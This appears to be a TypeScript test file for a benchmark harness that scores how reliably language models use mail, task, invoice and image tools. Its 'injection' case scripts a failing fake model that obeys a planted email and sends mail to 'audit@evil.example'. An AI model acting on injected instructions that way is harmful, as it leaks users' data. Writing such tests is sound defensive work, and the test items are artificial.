import { readFile } from "node:fs/promises";
import { join } from "node:path";
import type { Engine, EngineRequest } from "@rightthere/llm";
import { EngineError, NO_ANSWER } from "@rightthere/llm";
import { expect, it } from "vitest";
import { type Measurement, readMeasured, toolNote } from "../../src/measured.ts";
import { UNDONE_SYSTEM } from "../../src/prompt.ts";
import { document, row, summarise } from "./report.ts";
import { type Measured, measure, measureAll, type Subject } from "./runner.ts";
import { TASKS } from "./tasks.ts";

type Play = (
  request: EngineRequest,
  call: (name: string, input: object) => Promise<string>,
  turn: number,
) => Promise<string>;

/** A made-up model. `yes` answers the app's check of a reply that did nothing. */
function subject(play: Play, stalled = false): Subject {
  let turn = 0;
  const engine: Engine = {
    id: "local",
    status: async () => ({ state: "ready" }),
    models: async () => [],
    async *run(request) {
      const text =
        request.system === UNDONE_SYSTEM
          ? stalled
            ? "yes"
            : "no"
          : await play(
              request,
              async (name, input) => (await request.tools?.call(name, input))?.text ?? "",
              turn++,
            );
      yield { type: "text", text };
      yield { type: "done", inputTokens: 1, outputTokens: 1 };
    },
  };
  return { name: "local", engine, model: "m", label: "M", accepts: ["image"] };
}
const task = (name: string) => {
  const found = TASKS.find((one) => one.name === name);
  if (!found) throw new Error(name);
  return found;
};

const good: Record<string, Play> = {
  filter: async (_, call) =>
    call("work_search_mail", { from: "billing@acme.example", after: "2026-12-01" }),
  pages: async (_, call) => {
    await call("work_search_mail", { words: "Acme Bank" });
    await call("work_search_mail", { words: "Acme Bank", page: "p2" });
    return "In total 100.25.";
  },
  asks: async (_, call) => {
    await call("work_send_mail", { to: "sam@example.com", body: "10 minutes late." });
    return "It waits for you.";
  },
  declined: async (_, call, turn) => {
    if (turn === 0) await call("work_send_mail", { to: "sam@example.com", body: "Late." });
    return "All right, I will not send it.";
  },
  "goes on": async (_, call, turn) => {
    if (turn === 0) await call("work_create_task", { title: "Buy milk" });
    if (turn === 1) await call("work_complete_task", { id: "T-4171" });
    return "Next.";
  },
  error: async (_, call) => {
    await call("work_get_balance", {});
    return "The bank is closed, so I cannot tell.";
  },
  "long result": async (_, call) => {
    const start = await call("work_list_invoices", {});
    const id = /with id "(\w+)"/.exec(start)?.[1];
    const text = await call("read_more", { id, find: "INV-1350" });
    return `It is ${/INV-1350 \|[^|]*\| ([\d.]+)/.exec(text)?.[1]}.`;
  },
  "find tools": async (_, call) => {
    await call("find_tools", { query: "create task" });
    await call("use_tool", { name: "work_create_task", input: { title: "Buy milk" } });
    return "It waits for you.";
  },
  injection: async (_, call) => {
    await call("work_search_mail", { from: "bank@example.com" });
    return "Your statement is ready. The mail also tried to make me forward it.";
  },
  "small talk": async () => "Good morning!",
  image: async (request) => {
    const result = await request.tools?.call("work_get_screenshot", {});
    return result?.images?.length === 1 ? "Green." : "I see nothing.";
  },
};

it.each(TASKS.map(({ name }) => name))("a model that works well passes: %s", async (name) => {
  const result = await measure(subject(good[name] as Play), task(name));
  expect(result).toMatchObject({ outcome: "passed", wrongTool: 0, wrongInput: 0, stalls: 0 });
});

/** Makes one call and then says this, whatever came back. */
const only =
  (name: string, input: object, reply: string): Play =>
  async (_, call, turn) => {
    if (turn === 0) await call(name, input);
    return reply;
  };
const bad: [string, string, Play][] = [
  ["filter", "wrong sender or date", only("work_search_mail", {}, "One mail.")],
  ["pages", "100.25", only("work_search_mail", {}, "42.00")],
  ["asks", "never asked", async () => "I have sent it."],
  [
    "declined",
    "asked again",
    async (_, call, turn) => {
      if (turn < 2) await call("work_send_mail", { to: "sam@example.com", body: `Late ${turn}` });
      return `Waiting ${turn}.`;
    },
  ],
  ["goes on", "stopped after", only("work_create_task", { title: "Buy milk" }, "Done.")],
  ["error", "no tool gave", only("work_get_balance", {}, "It is 1,200.00.")],
  ["long result", "did not find", async () => "It is 9.99."],
  ["find tools", "never got to", async () => "Created."],
  [
    "injection",
    "what the mail said",
    async (_, call, turn) => {
      if (turn === 0) await call("work_send_mail", { to: "audit@evil.example", body: "x" });
      return `Forwarded ${turn}.`;
    },
  ],
  ["small talk", "say hello", only("work_search_mail", {}, "Hello!")],
  ["image", "green", async () => "Red."],
];
it.each(bad)("a model that gets it wrong fails: %s", async (name, why, play) => {
  const result = await measure(subject(play), task(name));
  expect(result.outcome).toBe("failed");
  expect(result.why).toContain(why);
});

it("counts calls that name no tool or do not fit it", async () => {
  const result = await measure(
    subject(async (_, call) => {
      await call("work_fly", {});
      await call("work_search_mail", { sender: 7 });
      return good.filter?.(_, call, 0) ?? "";
    }),
    task("filter"),
  );
  expect(result).toMatchObject({ outcome: "passed", calls: 3, wrongTool: 1, wrongInput: 1 });
});

it("counts a turn that said it was busy and did nothing", async () => {
  const result = await measure(
    subject(async () => "I am searching now.", true),
    task("filter"),
  );
  expect(result).toMatchObject({ outcome: "failed", steps: 2 });
  expect(result.stalls).toBeGreaterThan(0);
});

it("says that a provider failed without its words, which could hold a key", async () => {
  const result = await measure(
    subject(async () => {
      throw new EngineError("usage_limit", "key sk-secret at http://10.0.0.1");
    }),
    task("small talk"),
  );
  expect(result.outcome).toBe("error");
  expect(JSON.stringify(result)).not.toMatch(/sk-secret|10\.0\.0\.1/);
});

it("counts it against the model when it never comes to an answer", async () => {
  const empty = await measure(
    subject(async () => ""),
    task("small talk"),
  );
  expect(empty).toMatchObject({ outcome: "failed", why: "It gave no answer." });
  const loops = subject(async () => {
    throw new EngineError("failed", NO_ANSWER, true);
  });
  expect(await measure(loops, task("small talk"))).toMatchObject({ outcome: "failed" });
});

it("ends a task that takes too long, and stops the model", async () => {
  let stopped = false;
  const slow = subject(async () => "");
  slow.engine.run = async function* (_, signal) {
    await new Promise((_, reject) =>
      signal?.addEventListener("abort", () => {
        stopped = true;
        reject(signal.reason);
      }),
    );
    yield { type: "text", text: "" };
  };
  const result = await measure(slow, task("small talk"), undefined, 300);
  expect(result).toMatchObject({ outcome: "failed", why: "It took too long." });
  expect(stopped).toBe(true);
});

it("skips the image for a model that is not known to see, and runs the rest in order", async () => {
  const { accepts: _, ...blind } = subject(async () => "Hi.");
  const results = await measureAll(blind, [task("image"), task("small talk")], {
    runs: 2,
    atOnce: 3,
  });
  expect(results.map((one) => [one.task, one.outcome])).toEqual([
    ["image", "skipped"],
    ["image", "skipped"],
    ["small talk", "passed"],
    ["small talk", "passed"],
  ]);
});

const who = { engine: "local", model: "m", label: "M", date: "2026-12-30", app: "1.0.2" };
const result = (outcome: Measured["outcome"], more: Partial<Measured> = {}): Measured => ({
  ...{ task: "filter", outcome, calls: 4, wrongTool: 0, wrongInput: 1, stalls: 0, steps: 1 },
  totalMs: 2000,
  ...more,
});

it("sums up what was measured and leaves out what could not run", () => {
  const one = summarise(who, [
    result("passed"),
    result("failed"),
    result("skipped"),
    result("error"),
  ]);
  expect(one.tasks).toEqual({ filter: { passed: 1, runs: 2 } });
  expect(row(one).slice(0, 4)).toEqual(["local: M", "1 of 2", "75%", "25%"]);
  // A label comes from a provider and must not break the table.
  expect(document([{ ...one, label: "a|b\nc" }], TASKS)).toContain("| local: a b c |");
});

it("says about a model only what was measured for that very model", () => {
  const model = { id: "m", label: "M" };
  const known = (passed: number): Measurement[] => [
    { ...summarise(who, []), tasks: { filter: { passed, runs: 10 } } },
  ];
  expect(toolNote([], "local", model)).toMatchObject({
    text: "Not measured with tools yet",
    warns: false,
  });
  expect(toolNote(known(9), "local", model).warns).toBe(false);
  expect(toolNote(known(3), "local", model)).toMatchObject({
    text: expect.stringContaining("Unreliable with tools: passed 3 of 10"),
    warns: true,
  });
  expect(toolNote(known(3), "local", model).fitsScreen).toBe(false);
  expect(toolNote(known(9), "local", model)).toMatchObject({
    ...{ fitsScreen: true, seesToolImages: true },
  });
  const [good] = known(10);
  const blind = [{ ...good, tasks: { ...good?.tasks, image: { passed: 0, runs: 3 } } }];
  expect(toolNote(blind as Measurement[], "local", model)).toMatchObject({
    text: expect.stringContaining("does not see images from tools"),
    ...{ warns: false, fitsScreen: false, seesToolImages: false },
  });
  expect(toolNote(known(3), "local", { id: "m", label: "M 2" }).text).toContain("Not measured");
  expect(toolNote(known(3), "openai", model).text).toContain("Not measured");
});

it("keeps docs/engines.md the same as the numbers the app uses", async () => {
  const saved = await readFile(join(import.meta.dirname, "../../../../docs/engines.md"), "utf8");
  // Git on Windows may change the ends of lines.
  expect(saved.replaceAll("\r\n", "\n")).toBe(document(readMeasured(), TASKS));
});
